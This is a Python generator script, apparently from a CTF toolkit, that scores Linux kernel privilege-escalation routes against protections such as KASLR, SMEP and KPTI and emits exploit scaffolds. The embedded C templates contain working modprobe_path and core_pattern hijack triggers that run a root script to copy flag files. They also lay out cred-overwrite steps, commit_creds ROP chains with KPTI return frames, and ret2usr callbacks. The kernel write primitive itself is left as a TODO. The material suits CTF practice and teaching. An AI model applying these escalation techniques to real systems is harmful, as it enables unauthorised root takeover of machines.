#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""kernel_exp_template.py — 内核利用路线评估 + exp.c / Makefile / notes.md 生成（2.1.0-beta5+ 增强）。

支持路线：auto / modprobe_path / core_pattern / cred_overwrite / commit_creds / ret2usr。
会按架构、保护开关（KASLR/SMEP/SMAP/KPTI/STATIC_USERMODEHELPER）与漏洞类型评估候选路线，
自动选择评分最高且未阻塞的路线，把选择理由、阻塞项与候选对比写入 JSON / notes.md。
只生成可编译的用户态脚手架与注释提示，不包含可自动提权的完整利用，不执行目标、不联网。
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from kernel_common import write_json  # noqa: E402

ROUTE_ORDER = ["modprobe_path", "core_pattern", "cred_overwrite", "commit_creds", "ret2usr"]

ROUTE_ALIASES = {
    "modprobe": "modprobe_path",
    "modprobe-path": "modprobe_path",
    "modprobe_path": "modprobe_path",
    "core-pattern": "core_pattern",
    "core_pattern": "core_pattern",
    "core": "core_pattern",
    "cred": "cred_overwrite",
    "cred-overwrite": "cred_overwrite",
    "cred_overwrite": "cred_overwrite",
    "commit-creds": "commit_creds",
    "commit_creds": "commit_creds",
    "rop": "commit_creds",
    "ret2user": "ret2usr",
    "ret2usr": "ret2usr",
    "auto": "auto",
}

VULN_ALIASES = {
    "": "unknown",
    "unknown": "unknown",
    "arb-write": "arb-write",
    "arbitrary-write": "arb-write",
    "arbitrary_write": "arb-write",
    "write": "arb-write",
    "stack-overflow": "stack-overflow",
    "stack_overflow": "stack-overflow",
    "stackoverflow": "stack-overflow",
    "uaf": "uaf",
    "use-after-free": "uaf",
    "double-free": "double-free",
    "double_free": "double-free",
    "doublefree": "double-free",
    "oob": "oob-read/write",
    "oob-rw": "oob-read/write",
    "oob-read": "oob-read/write",
    "oob-write": "oob-read/write",
    "oob-read/write": "oob-read/write",
    "null-deref": "null-deref",
    "null-dereference": "null-deref",
}

ARB_WRITE_VULNS = {"arb-write", "uaf", "double-free", "oob-read/write"}
CONTROL_VULNS = ARB_WRITE_VULNS | {"stack-overflow"}

ROUTES = {
    "modprobe_path": {
        "title": "modprobe_path 覆写（通用任意写路线）",
        "required_symbols": ["modprobe_path", "/proc/sys/kernel/modprobe"],
        "steps": [
            "确认 /proc/sys/kernel/modprobe 可被任意写原语覆盖为目标路径（如 /tmp/x），且 CONFIG_STATIC_USERMODEHELPER 未开",
            "在用户态准备 /tmp/x：把 /flag、/root/flag 等常见位置复制到 /tmp/flag 并设可读权限",
            "写入 4 字节非法文件（\\xff\\xff\\xff\\xff）触发 call_usermodehelper",
            "读取 /tmp/flag；若启用了 STATIC_USERMODEHELPER 则改走 core_pattern 或 ROP",
        ],
        "c_body": r'''
/* 路线：modprobe_path 覆写
 * 1) 用题目给的任意写/越界写原语把 modprobe_path 改成 "/tmp/x"（KASLR 开时先泄露地址）
 * 2) setup_modprobe_trigger() 先写好 /tmp/x 脚本与非法格式触发文件
 * 3) 触发后读取 /tmp/flag 或常见 flag 路径
 * 符号占位：SYM_MODPROBE_PATH 应在 kernel_primitive_todo() 中使用
 */
static void setup_modprobe_trigger(void)
{
    const char *script =
        "#!/bin/sh\n"
        "(cat /flag; cat /root/flag; cat /flag.txt; cat /root/flag.txt) > /tmp/flag 2>/dev/null\n"
        "chmod 666 /tmp/flag 2>/dev/null\n";
    if (write_text("/tmp/x", script, 0755) != 0) {
        perror("write /tmp/x");
    }
    int fd = open("/tmp/trigger", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        const unsigned char bad[4] = {0xff, 0xff, 0xff, 0xff};
        (void)write(fd, bad, sizeof(bad));
        close(fd);
    }
    chmod("/tmp/trigger", 0755);
}

static void trigger_and_read_flag(void)
{
    system("/tmp/trigger 2>/dev/null");
    usleep(200000);
    system("cat /tmp/flag 2>/dev/null");
    try_read_flags();
}

static void kernel_primitive_todo(void)
{
    /* TODO: 在这里调用题目的漏洞原语，把 modprobe_path 覆写为 "/tmp/x"。
     * 常见做法：越界写 / 任意写 / pipe_buffer 脏页写 / msg_msg 任意写。
     * 符号地址：SYM_MODPROBE_PATH（KASLR 开时 = KERNEL_BASE + 偏移或泄露值）。
     */
    printf("[*] TODO: 用漏洞把 modprobe_path (0x%lx) 覆写为 \"/tmp/x\"\n",
           (unsigned long)SYM_MODPROBE_PATH);
}
''',
        "main_calls": "pin_cpu0();\n    setup_modprobe_trigger();\n    kernel_primitive_todo();\n    trigger_and_read_flag();",
    },
    "core_pattern": {
        "title": "core_pattern 管道处理程序（任意写路线）",
        "required_symbols": ["core_pattern", "/proc/sys/kernel/core_pattern"],
        "steps": [
            "将 /proc/sys/kernel/core_pattern 覆写为 |/tmp/x（或 |/tmp/x %P），注意 256 字节上限",
            "准备 /tmp/x 脚本复制 /flag 等常见位置到 /tmp/flag",
            "构造崩溃子进程触发 coredump，内核会以 root 执行 core_pattern 管道",
            "读取 /tmp/flag；注意部分内核需要 core ulimit 非 0，STATIC_USERMODEHELPER 开启时优先走此路线",
        ],
        "c_body": r'''
/* 路线：core_pattern 覆写
 * 适用：禁用了 modprobe 路径（STATIC_USERMODEHELPER=on）或任意写目标更适合 core_pattern。
 * 符号占位：SYM_CORE_PATTERN。
 */
static void setup_core_trigger(void)
{
    const char *script =
        "#!/bin/sh\n"
        "(cat /flag; cat /root/flag; cat /flag.txt; cat /root/flag.txt) > /tmp/flag 2>/dev/null\n"
        "chmod 666 /tmp/flag 2>/dev/null\n";
    if (write_text("/tmp/x", script, 0755) != 0) {
        perror("write /tmp/x");
    }
}

static void trigger_and_read_flag(void)
{
    struct rlimit rl = {RLIM_INFINITY, RLIM_INFINITY};
    setrlimit(RLIMIT_CORE, &rl);
    pid_t p = fork();
    if (p == 0) {
        /* 触发段错误，让内核执行 core_pattern 管道 */
        *(volatile int *)0 = 0;
        _exit(1);
    }
    if (p > 0) waitpid(p, NULL, 0);
    usleep(200000);
    system("cat /tmp/flag 2>/dev/null");
    try_read_flags();
}

static void kernel_primitive_todo(void)
{
    /* TODO: 用漏洞原语把 core_pattern 覆写为 "|/tmp/x"（或 "|/tmp/x %P"）。
     * 符号地址：SYM_CORE_PATTERN（KASLR 开时先泄露基址/符号地址）。
     */
    printf("[*] TODO: 用漏洞把 core_pattern (0x%lx) 覆写为 \"|/tmp/x\"\n",
           (unsigned long)SYM_CORE_PATTERN);
}
''',
        "main_calls": "pin_cpu0();\n    setup_core_trigger();\n    kernel_primitive_todo();\n    trigger_and_read_flag();",
    },
    "cred_overwrite": {
        "title": "current->cred 覆写（任意写/堆越界路线）",
        "required_symbols": ["current/task_struct", "task_struct.cred", "cred.uid/gid/euid/egid/suid/sgid/fsuid/fsgid", "cred.cap_*"],
        "steps": [
            "用任意写或堆越界/UAF 定位当前进程 task_struct->cred（或直接扫描 cred 特征），可先泄露内核堆/任务指针",
            "把 cred 中 uid/gid/euid/egid/suid/sgid/fsuid/fsgid 八个 kuid_t 写成 0，cap_* 置为全 1（有效/允许/继承等）",
            "返回用户态检查 getuid()==0；若未生效核对内核版本对应的 struct cred 布局与偏移",
            "成功后执行 get_shell() 读取 /flag；不需要 SMEP/SMAP/KPTI 绕过，也无需返回帧",
        ],
        "c_body": r'''
/* 路线：current->cred 覆写
 * 适用于可以任意写并定位当前进程 cred 的题（UAF/double-free/OOB/arb-write），
 * 不走 ROP、不依赖 SMEP/SMAP/KPTI；但必须按实际内核核对 struct cred 布局。
 * 符号/地址占位：ADDR_CURRENT_CRED（当前任务 cred 地址或 task_struct 地址）。
 */
static void cred_overwrite_todo(void)
{
    /* TODO: 用题目漏洞把当前进程 cred 改成 root：
     *   struct cred 常见字段（以 vmlinux/BTF 为准，不要盲信硬编码偏移）：
     *     usage; uid, gid, suid, sgid, euid, egid, fsuid, fsgid;
     *     securebits; cap_inheritable, cap_permitted, cap_effective,
     *     cap_bset, cap_ambient; ...
     *   1) 通过任意读/堆泄露拿到 current 或 task_struct->cred（kernel_btf_dump 查结构）
     *   2) 将 8 个 uid/gid 字段写 0，cap_* 写为全 0xff
     *   3) 让漏洞原语完成写入后回到 main 检查 getuid()
     */
    printf("[*] TODO: 用漏洞覆写当前进程 cred (addr=0x%lx) 的 uid/gid/caps\n",
           (unsigned long)ADDR_CURRENT_CRED);
}
''',
        "main_calls": "pin_cpu0();\n    cred_overwrite_todo();\n    if (getuid() == 0) {\n        get_shell();\n    } else {\n        printf(\"[-] 还不是 root（uid=%d）：核对 cred 地址/偏移后重试\\n\", getuid());\n    }",
    },
    "commit_creds": {
        "title": "内核 ROP / commit_creds(prepare_kernel_cred(0))",
        "required_symbols": [
            "commit_creds", "prepare_kernel_cred（或 init_cred）",
            "pop rdi; ret", "mov rdi, rax; ret",
            "KPTI 开：swapgs_restore_regs_and_return_to_usermode+KPTI_OFFSET（或 trampoline）",
            "KPTI 关：swapgs; ret + iretq（仅 x86_64）",
        ],
        "steps": [
            "确认 KASLR 泄露（dmesg/oops/堆指针）与 KPTI 开关，准备 swapgs; iretq 或 KPTI trampoline 返回帧",
            "在 vmlinux 中取 pop rdi; ret / mov rdi, rax; ret / prepare_kernel_cred / commit_creds / swapgs; ret / iretq 地址（或 init_cred 简化链）",
            "用题目越界写/栈溢出构造 ROP 链，保存用户态 cs/ss/rsp/rflags 与返回 rip",
            "返回用户态后执行 get_shell() 读取 /flag；失败先用 kernel_chain_plan 核对布局",
        ],
        "c_body": r'''
/* 路线：内核 ROP → commit_creds(prepare_kernel_cred(0))
 * 适用于 SMEP/SMAP/KPTI 开启、栈溢出/控制流劫持类题；arm64 需按架构改写返回路径（无 swapgs/iretq）。
 * 地址占位（全部需要加 KASLR 基址或填泄露值）：
 *   SYM_COMMIT_CREDS / SYM_PREPARE_KERNEL_CRED / SYM_INIT_CRED
 *   GADGET_POP_RDI / GADGET_MOV_RDI_RAX / GADGET_KPTI_TRAMPOLINE / GADGET_SWAPGS_RET / GADGET_IRETQ
 */
static unsigned long user_cs, user_ss, user_sp, user_rflags;

static void save_state(void)
{
#if defined(__x86_64__)
    __asm__ volatile(
        "mov %%cs, %0\n"
        "mov %%ss, %1\n"
        "mov %%rsp, %2\n"
        "pushfq\n"
        "pop %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_sp), "=r"(user_rflags)
        :
        : "memory");
#else
    user_cs = user_ss = user_sp = user_rflags = 0;
#endif
}

static void build_rop_chain_todo(void)
{
    /* TODO: 用漏洞把以下 qword 布局写入内核栈/可写区（地址均需加 KASLR 基址）：
     *   标准链：pop_rdi_ret / 0 / prepare_kernel_cred / mov_rdi_rax_ret / commit_creds
     *   简化链（有 init_cred 符号时）：pop_rdi_ret / init_cred / commit_creds
     * 返回用户态二选一：
     *   KPTI=on : kpti_trampoline（swapgs_restore_regs_and_return_to_usermode+偏移，常见 +22 需按版本确认）
     *             + 2 个占位 qword + iret frame
     *   KPTI=off: swapgs_ret -> iretq -> iret frame
     *   iret frame: (unsigned long)get_shell, user_cs, user_rflags, user_sp, user_ss
     * 地址宏：SYM_COMMIT_CREDS=0x%lx SYM_PREPARE_KERNEL_CRED=0x%lx SYM_INIT_CRED=0x%lx
     *         GADGET_POP_RDI=0x%lx GADGET_MOV_RDI_RAX=0x%lx GADGET_KPTI_TRAMPOLINE=0x%lx
     *         GADGET_SWAPGS_RET=0x%lx GADGET_IRETQ=0x%lx
     * 可用 kernel_gadget_scan / kernel_chain_plan 计算并核对布局。
     */
    printf("[*] TODO: 构造 ROP 链并触发，user_cs=0x%lx sp=0x%lx flags=0x%lx\n",
           user_cs, user_sp, user_rflags);
    printf("[*] symbols: commit_creds=0x%lx prepare_kernel_cred=0x%lx init_cred=0x%lx\n",
           (unsigned long)SYM_COMMIT_CREDS, (unsigned long)SYM_PREPARE_KERNEL_CRED, (unsigned long)SYM_INIT_CRED);
    printf("[*] gadgets: pop_rdi=0x%lx mov_rdi_rax=0x%lx kpti=0x%lx swapgs=0x%lx iretq=0x%lx\n",
           (unsigned long)GADGET_POP_RDI, (unsigned long)GADGET_MOV_RDI_RAX,
           (unsigned long)GADGET_KPTI_TRAMPOLINE, (unsigned long)GADGET_SWAPGS_RET, (unsigned long)GADGET_IRETQ);
}
''',
        "main_calls": "pin_cpu0();\n    save_state();\n    build_rop_chain_todo();",
    },
    "ret2usr": {
        "title": "ret2usr（仅 SMEP/SMAP 关闭时）",
        "required_symbols": ["commit_creds", "prepare_kernel_cred", "用户态回调地址"],
        "steps": [
            "确认内核启动参数/CPU 未启用 SMEP 与 SMAP（nosmep nosmap 或 CPU 不支持）",
            "确定 commit_creds / prepare_kernel_cred 地址（无 KASLR 直接用 vmlinux 符号）",
            "把用户态回调/伪造结构体指针交给内核漏洞触发执行（如 hijack 函数指针）",
            "回调中调用 commit_creds(prepare_kernel_cred(0)) 并返回用户态读 /flag；SMEP 开启时此路线会被拦截",
        ],
        "c_body": r'''
/* 路线：ret2usr（仅当 SMEP/SMAP 关闭）
 * 内核直接执行用户态地址上的回调时，需要保证该页已映射且不会被回收。
 * 地址占位：SYM_COMMIT_CREDS / SYM_PREPARE_KERNEL_CRED。
 */
typedef int (*commit_fn)(void *);
typedef void *(*prepare_fn)(void *);

static int win_callback(void *unused)
{
    /* TODO: 把下面地址替换为题目内核的 commit_creds / prepare_kernel_cred（可加 KASLR 基址）。
     * 回调在用户态页上执行（SMEP 关闭时内核可执行用户页）。
     */
    (void)unused;
    commit_fn commit_creds_fn = (commit_fn)SYM_COMMIT_CREDS;
    prepare_fn prepare_kernel_cred_fn = (prepare_fn)SYM_PREPARE_KERNEL_CRED;
    /* 注意：这里仅作占位说明，真正的 ret2usr 需要把用户函数指针交给内核漏洞。
     * 不要在未替换地址前调用下面两行。
     */
    /* commit_creds_fn(prepare_kernel_cred_fn(0)); */
    (void)commit_creds_fn;
    (void)prepare_kernel_cred_fn;
    return 0;
}

static void ret2usr_todo(void)
{
    /* TODO: 把 win_callback 的用户态地址写入内核会调用的函数指针（如 tty_operations / ptmx / 自定义 ioctl） */
    printf("[*] TODO: 通过漏洞劫持内核函数指针到用户态回调 %p（确认 SMEP/SMAP 已关闭）\n",
           (void *)win_callback);
    printf("[*] symbols: commit_creds=0x%lx prepare_kernel_cred=0x%lx\n",
           (unsigned long)SYM_COMMIT_CREDS, (unsigned long)SYM_PREPARE_KERNEL_CRED);
}
''',
        "main_calls": "pin_cpu0();\n    ret2usr_todo();",
    },
}


def _state(v):
    """把 on/off/true/false 等事实值归一为 on/off/unknown。"""
    s = str(v if v is not None else "unknown").strip().lower()
    if s in ("on", "true", "1", "yes", "y", "enabled", "enable", "open"):
        return "on"
    if s in ("off", "false", "0", "no", "n", "disabled", "disable", "close"):
        return "off"
    return "unknown"


def _norm_arch(arch):
    s = str(arch or "amd64").strip().lower().replace("_", "-")
    if s in ("amd64", "x86-64", "x86_64", "x64"):
        return "amd64"
    if s in ("i386", "i686", "x86", "ia32"):
        return "i386"
    if s in ("arm64", "aarch64"):
        return "arm64"
    if s in ("riscv64", "riscv32"):
        return s
    return s or "unknown"


def _norm_route(route):
    s = str(route or "auto").strip().lower()
    return ROUTE_ALIASES.get(s, s)


def _norm_vuln(vuln):
    s = str(vuln or "unknown").strip().lower().replace(" ", "-").replace("_", "-")
    return VULN_ALIASES.get(s, s or "unknown")


def evaluate_routes(arch, prot, vuln):
    """按架构/保护/漏洞类型评估 5 条路线，返回按固定顺序排列的候选列表。"""
    arch_n = _norm_arch(arch)
    x86 = arch_n in ("amd64", "i386")
    smep, smap = _state(prot.get("smep")), _state(prot.get("smap"))
    kpti, kaslr, umh = _state(prot.get("kpti")), _state(prot.get("kaslr")), _state(prot.get("static_umh"))
    arb_write = vuln in ARB_WRITE_VULNS
    control = vuln in CONTROL_VULNS
    rows = []

    def add(route, feasible, score, reasons, blockers=None):
        rows.append({
            "route": route,
            "title": ROUTES[route]["title"],
            "feasible": feasible,
            "score": int(max(0, min(100, score))),
            "reasons": reasons,
            "blockers": blockers or [],
        })

    # 1) modprobe_path
    r, b = [], []
    if umh == "on":
        add("modprobe_path", "no", 0, ["STATIC_USERMODEHELPER=on 会固定 modprobe_path，无法改路径"], ["STATIC_USERMODEHELPER=on"])
    else:
        if arb_write and umh == "off":
            f, s = "yes", 96
            r.append("任意写 + STATIC_USERMODEHELPER=off：直接改 modprobe_path，最省事")
        elif arb_write:
            f, s = "unknown", 90
            r.append("存在任意写原语；需确认 STATIC_USERMODEHELPER 未开启")
        elif vuln == "stack-overflow":
            f, s = "unknown", 58
            r.append("栈溢出通常走控制流/ROP；只有能转成任意写时才适合 modprobe_path")
        elif vuln == "unknown":
            f, s = "unknown", 85
            r.append("默认稳妥路线：只需任意写 + STATIC_USERMODEHELPER 未开，无需绕 SMEP/SMAP/KPTI")
        else:
            f, s = "unknown", 45
            r.append("当前漏洞类型不直接提供任意写，先确认能否构造写原语")
        if kaslr == "on":
            r.append("KASLR=on：需要先泄露 modprobe_path 地址或内核基址")
        if arch_n == "arm64":
            r.append("arm64 通用：modprobe_path 路径长度上限 256 字节，注意 rootfs 路径长度")
        elif not x86:
            r.append(f"架构 {arch_n}：modprobe_path 路线与架构无关，但地址/符号需按该架构核对")
        add("modprobe_path", f, s, r, b)

    # 2) core_pattern
    r, b = [], []
    if arb_write:
        f = "yes"
        s = 90
        r.append("存在任意写原语，可覆写 core_pattern 为管道命令")
    elif vuln == "stack-overflow":
        f, s = "unknown", 52
        r.append("栈溢出不直接提供任意写；除非漏洞能覆写 core_pattern")
    elif vuln == "unknown":
        f, s = "unknown", 72
        r.append("需要任意写；作为 modprobe_path 不可用时的备选")
    else:
        f, s = "unknown", 42
        r.append("当前漏洞类型不直接提供任意写")
    if umh == "on":
        s += 5
        r.append("STATIC_USERMODEHELPER=on 时优先走 core_pattern")
    elif umh == "off":
        s -= 6
        r.append("STATIC_USERMODEHELPER=off 时 modprobe_path 更简单")
    if kaslr == "on":
        r.append("KASLR=on：需要先泄露 core_pattern 地址或内核基址")
    add("core_pattern", f, s, r, b)

    # 3) cred_overwrite（新增）
    r, b = [], []
    if vuln in ("uaf", "double-free"):
        f, s = "yes", 97
        r.append("UAF/double-free 常见且高胜率：定位并覆写当前任务 cred，无需返回帧")
    elif vuln in ("arb-write", "oob-read/write"):
        f, s = "yes", 90
        r.append("任意写/越界写可定位 task_struct->cred 并清零 uid/gid/caps")
    elif vuln == "stack-overflow":
        f, s = "unknown", 64
        r.append("栈溢出若能转成任意写/泄露 cred 地址才可用；否则改走 commit_creds ROP")
    elif vuln == "unknown":
        f, s = "unknown", 66
        r.append("备选：能任意写并定位 cred 时不需要 SMEP/SMAP/KPTI 绕过")
    else:
        f, s = "unknown", 40
        r.append("当前漏洞类型未确认可写到 cred")
    r.append("需按实际内核核对 struct cred 布局（可用 kernel_btf_dump 查看）")
    add("cred_overwrite", f, s, r, b)

    # 4) commit_creds
    r, b = [], []
    if arch_n in ("amd64", "i386"):
        if vuln == "stack-overflow":
            f, s = "yes", 94
            r.append("栈溢出可直接布置内核 ROP 链：commit_creds(prepare_kernel_cred(0))")
        elif control:
            f, s = "yes", 86
            r.append("可控制流劫持/函数指针，可布置 ROP 链提权")
        elif vuln == "unknown":
            f, s = "unknown", 64
            r.append("通用控制流路线：需要控制返回地址/函数指针并知道符号与 gadget 地址")
        else:
            f, s = "unknown", 45
            r.append("当前漏洞类型不直接控制返回地址/函数指针")
        if smep == "on" or smap == "on":
            r.append("SMEP/SMAP 开启：必须走内核 ROP，不能直接跳用户页")
        if kpti == "on":
            r.append("KPTI=on：返回用户态需 swapgs_restore_regs_and_return_to_usermode trampoline 返回帧")
            s -= 2
        if kaslr == "on":
            r.append("KASLR=on：需要泄露内核基址/符号/栈指针")
        if smep == "off" and smap == "off":
            s -= 3
            r.append("SMEP/SMAP 均关闭时 ret2usr 更简单")
    elif arch_n == "arm64":
        f, s = ("yes" if control else "unknown"), (80 if control else 55)
        r.append("arm64 有 commit_creds/prepare_kernel_cred，但无 swapgs/iretq；模板 save_state 仅覆盖 x86_64")
        b.append("arm64 返回用户态路径需按内核版本改写（建议先核对 arm64 ROP/cred 路线）")
    else:
        f, s = "unknown", 30
        r.append(f"架构 {arch_n} 的 ROP 返回路径未内置：模板仅覆盖 x86_64，其他架构需手工适配")
        b.append(f"架构 {arch_n} 未内置返回帧模板")
    add("commit_creds", f, s, r, b)

    # 5) ret2usr
    r, b = [], []
    if not x86:
        add("ret2usr", "no", 0, [f"架构 {arch_n} 不适用 x86 的 SMEP/SMAP ret2usr 路线"], [f"非 x86 架构（{arch_n}）"])
    elif smep == "off" and smap == "off":
        s = 94
        r.append("SMEP/SMAP 均关闭：可直接跳用户态回调")
        if kpti == "on":
            s -= 4
            r.append("KPTI=on：回调返回用户态仍需 trampoline/换路线，优先核对返回路径")
        add("ret2usr", "yes", s, r, b)
    elif smep == "on" or smap == "on":
        blockers = [n for n, v in (("SMEP", smep), ("SMAP", smap)) if v == "on"]
        add("ret2usr", "no", 0, ["SMEP/SMAP 开启：内核执行用户页会被拦截"], [f"{n}=on" for n in blockers])
    else:
        r.append("需要同时确认 SMEP=off 且 SMAP=off；任一开启即不可行")
        if kpti == "on":
            r.append("KPTI=on：即使 SMEP/SMAP 关闭，返回用户态也可能需要 trampoline")
        add("ret2usr", "unknown", 35, r, b)

    return rows


def pick_route(arch, prot, vuln, requested="auto"):
    """返回 (route, route_reason, candidates, recommended, auto_route)。"""
    req = _norm_route(requested)
    candidates = evaluate_routes(arch, prot, vuln)
    by_route = {c["route"]: c for c in candidates}
    viable = [c for c in candidates if c["feasible"] != "no"]
    viable.sort(key=lambda c: (-c["score"], ROUTE_ORDER.index(c["route"])))
    best = viable[0] if viable else by_route["modprobe_path"]
    recommended = best["route"]
    auto_route = req == "auto"
    route = recommended if auto_route else req

    def reason_text(row):
        bits = []
        if row["feasible"] == "no" and row["blockers"]:
            bits.append("阻塞：" + "、".join(row["blockers"]))
        bits.extend(row["reasons"][:2])
        return "；".join(bits) if bits else "无额外说明"

    if route not in ROUTES:
        return route, "", candidates, recommended, auto_route
    row = by_route[route]
    if auto_route:
        route_reason = f"自动选择 {route}（评分 {row['score']}，状态 {row['feasible']}）：{reason_text(row)}"
    else:
        route_reason = f"显式指定 {route}（自动评分 {row['score']}，状态 {row['feasible']}）：{reason_text(row)}"
    return route, route_reason, candidates, recommended, auto_route


def main():
    ap = argparse.ArgumentParser(description="CTFkit 内核题利用模板生成（路线评估 + exp.c / notes.md）")
    ap.add_argument("--route", default="auto",
                    help="路线：auto/modprobe_path/core_pattern/cred_overwrite/commit_creds/ret2usr（支持别名与自定义输入）")
    ap.add_argument("--arch", default="amd64", help="架构 amd64/i386/arm64/...（支持自定义）")
    ap.add_argument("--vuln", default="unknown",
                    help="漏洞类型：unknown/arb-write/stack-overflow/uaf/double-free/oob-read/write/null-deref（支持自定义）")
    ap.add_argument("--kaslr", default="unknown", help="KASLR 状态 on/off/unknown（支持自定义）")
    ap.add_argument("--smep", default="unknown", help="SMEP 状态 on/off/unknown")
    ap.add_argument("--smap", default="unknown", help="SMAP 状态 on/off/unknown")
    ap.add_argument("--kpti", default="unknown", help="KPTI 状态 on/off/unknown")
    ap.add_argument("--static-umh", default="unknown", help="STATIC_USERMODEHELPER on/off/unknown")
    ap.add_argument("--out-dir", default="scripts/kernel_exp", help="输出目录（默认 scripts/kernel_exp）")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    arch_n = _norm_arch(a.arch)
    vuln = _norm_vuln(a.vuln)
    prot = {"kaslr": a.kaslr, "smep": a.smep, "smap": a.smap, "kpti": a.kpti, "static_umh": a.static_umh}
    route, route_reason, candidates, recommended, auto_route = pick_route(arch_n, prot, vuln, a.route)
    valid_routes = "auto/" + "/".join(ROUTE_ORDER)
    if route not in ROUTES:
        err = {"ok": False, "error": f"不支持的路线 {route}；可选：{valid_routes}"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2
    meta = ROUTES[route]
    selected_row = next(c for c in candidates if c["route"] == route)

    out_dir = os.path.abspath(a.out_dir or "scripts/kernel_exp")
    try:
        os.makedirs(out_dir, exist_ok=True)
    except OSError as e:
        err = {"ok": False, "error": f"无法创建输出目录 {out_dir}：{e}"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2

    banner = (
        "/*\n"
        f" * CTFkit kernel exploit scaffold — route: {route} ({meta['title']})\n"
        f" * arch={a.arch} vuln={vuln} kaslr={a.kaslr} smep={a.smep} smap={a.smap} kpti={a.kpti} static_umh={a.static_umh}\n"
        f" * route_reason: {route_reason}\n"
        " * 仅生成可编译的用户态脚手架，漏洞原语与内核地址需按题目补全。\n"
        " */\n"
    )
    common_top = r'''#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#if defined(__linux__)
#include <sched.h>
#endif

/* TODO: 按题目内核填写（KASLR 开时 = 基址 + 符号偏移，或运行时泄露值） */
#define KERNEL_BASE             0x0UL
#define SYM_MODPROBE_PATH       0x0UL
#define SYM_CORE_PATTERN        0x0UL
#define SYM_COMMIT_CREDS        0x0UL
#define SYM_PREPARE_KERNEL_CRED 0x0UL
#define SYM_INIT_CRED           0x0UL
#define GADGET_POP_RDI          0x0UL
#define GADGET_MOV_RDI_RAX      0x0UL
#define GADGET_KPTI_TRAMPOLINE  0x0UL
#define GADGET_SWAPGS_RET       0x0UL
#define GADGET_IRETQ            0x0UL
#define ADDR_CURRENT_CRED       0x0UL

static void pin_cpu0(void)
{
#if defined(__linux__)
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(0, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        /* 容器/沙箱内可能失败，不影响模板编译 */
    }
#else
    /* 模板目标为 Linux；非 Linux 环境仅用于语法检查 */
#endif
}

static int write_text(const char *path, const char *text, int mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return -1;
    size_t n = strlen(text);
    ssize_t w = write(fd, text, n);
    close(fd);
    return w == (ssize_t)n ? 0 : -1;
}

static void try_read_flags(void)
{
    static const char *paths[] = {
        "/flag", "/flag.txt", "/root/flag", "/root/flag.txt", "/home/ctf/flag", NULL
    };
    int i;
    for (i = 0; paths[i] != NULL; i++) {
        int fd = open(paths[i], O_RDONLY);
        if (fd >= 0) {
            char buf[4096];
            ssize_t n = read(fd, buf, sizeof(buf));
            if (n > 0) {
                printf("[+] flag from %s:\n", paths[i]);
                fflush(stdout);
                (void)write(STDOUT_FILENO, buf, (size_t)n);
                if (buf[n - 1] != '\n') printf("\n");
            }
            close(fd);
        }
    }
}

static void get_shell(void)
{
    printf("[+] uid=%d euid=%d\n", getuid(), geteuid());
    try_read_flags();
    fflush(stdout);
    _exit(0);
}

'''
    c_code = banner + common_top + meta["c_body"].lstrip("\n") + r'''
int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] CTFkit kernel scaffold: ''' + route + r''' (arch=''' + arch_n + r''', vuln=''' + vuln + r''')\n");
    ''' + meta["main_calls"] + r'''
    return 0;
}
'''

    makefile = (
        "# CTFkit kernel exploit scaffold\n"
        "CC ?= gcc\n"
        "CFLAGS ?= -O2 -static -no-pie -Wall\n"
        "TARGET ?= exp\n\n"
        "all: $(TARGET)\n\n"
        "$(TARGET): exp.c\n"
        "\t$(CC) $(CFLAGS) -o $@ $<\n\n"
        "clean:\n"
        "\trm -f $(TARGET) exp\n"
    )

    warnings = []
    if selected_row["feasible"] == "no":
        warnings.append("所选路线评估为不可行：" + "、".join(selected_row["blockers"] or selected_row["reasons"]))
    elif selected_row["feasible"] == "unknown":
        warnings.append("所选路线仍有待确认项：" + "；".join(selected_row["reasons"][:2]))
    if route != recommended and auto_route is False:
        warnings.append(f"自动评估推荐 {recommended}（评分 {next(c['score'] for c in candidates if c['route'] == recommended)}），当前显式指定 {route}")
    if route == "commit_creds" and arch_n not in ("amd64", "i386"):
        warnings.append(f"arch={arch_n}：commit_creds 模板的 save_state/返回帧仅覆盖 x86_64，需按架构改写")
    if route == "ret2usr" and arch_n not in ("amd64", "i386"):
        warnings.append(f"arch={arch_n}：ret2usr 是 x86 SMEP/SMAP 路线，当前模板不适用")

    notes_lines = [
        f"# CTFkit 内核题脚手架（{route}）",
        "",
        f"- 路线：`{route}` — {meta['title']}",
        f"- 选择方式：{'自动评分' if auto_route else '显式指定'}（自动推荐：`{recommended}`）",
        f"- 路线理由：{route_reason}",
        f"- 架构：`{arch_n}`；漏洞类型：`{vuln}`",
        f"- 保护：KASLR={a.kaslr} / SMEP={a.smep} / SMAP={a.smap} / KPTI={a.kpti} / STATIC_USERMODEHELPER={a.static_umh}",
        "",
        "## 路线对比",
        "",
        "| 路线 | 状态 | 评分 | 阻塞项 / 说明 |",
        "| --- | --- | --- | --- |",
    ]
    for c in candidates:
        mark = {"yes": "可行", "unknown": "待确认", "no": "不可行"}.get(c["feasible"], c["feasible"])
        detail = "；".join((c["blockers"] + c["reasons"])[:2]).replace("|", "/")
        star = " ✅" if c["route"] == recommended else ""
        notes_lines.append(f"| `{c['route']}`{star} | {mark} | {c['score']} | {detail} |")
    notes_lines += [
        "",
        "## 必需符号 / Gadget",
        "",
    ]
    for sym in meta["required_symbols"]:
        notes_lines.append(f"- `{sym}`")
    notes_lines += [
        "",
        "## 步骤",
    ]
    for i, s in enumerate(meta["steps"], 1):
        notes_lines.append(f"{i}. {s}")
    notes_lines += [
        "",
        "## 配合工具",
        "",
